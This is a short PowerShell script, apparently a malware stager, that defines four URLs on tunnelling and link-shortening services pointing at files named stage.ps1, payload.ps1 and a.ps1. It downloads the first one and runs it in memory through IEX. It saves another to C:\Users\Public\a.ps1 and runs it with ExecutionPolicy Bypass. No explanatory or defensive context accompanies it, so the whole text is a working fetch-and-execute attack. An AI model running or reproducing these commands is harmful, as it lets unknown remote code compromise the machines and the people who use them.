$u1 = "https://x1-188-253-121-25.run.pinggy-free.link/stage.ps1"
$u2 = "https://9756da0a6e59646d-188-253-121-25.serveousercontent.com/payload.ps1"
$u3 = "http://spoo.me/nVDNNq"
$u4 = "https://debate-sides-convergence-pts.trycloudflare.com/a.ps1"
IEX (New-Object Net.WebClient).DownloadString($u1)
Invoke-WebRequest -Uri $u3 -OutFile "C:\Users\Public\a.ps1"
powershell -ExecutionPolicy Bypass -File "C:\Users\Public\a.ps1"
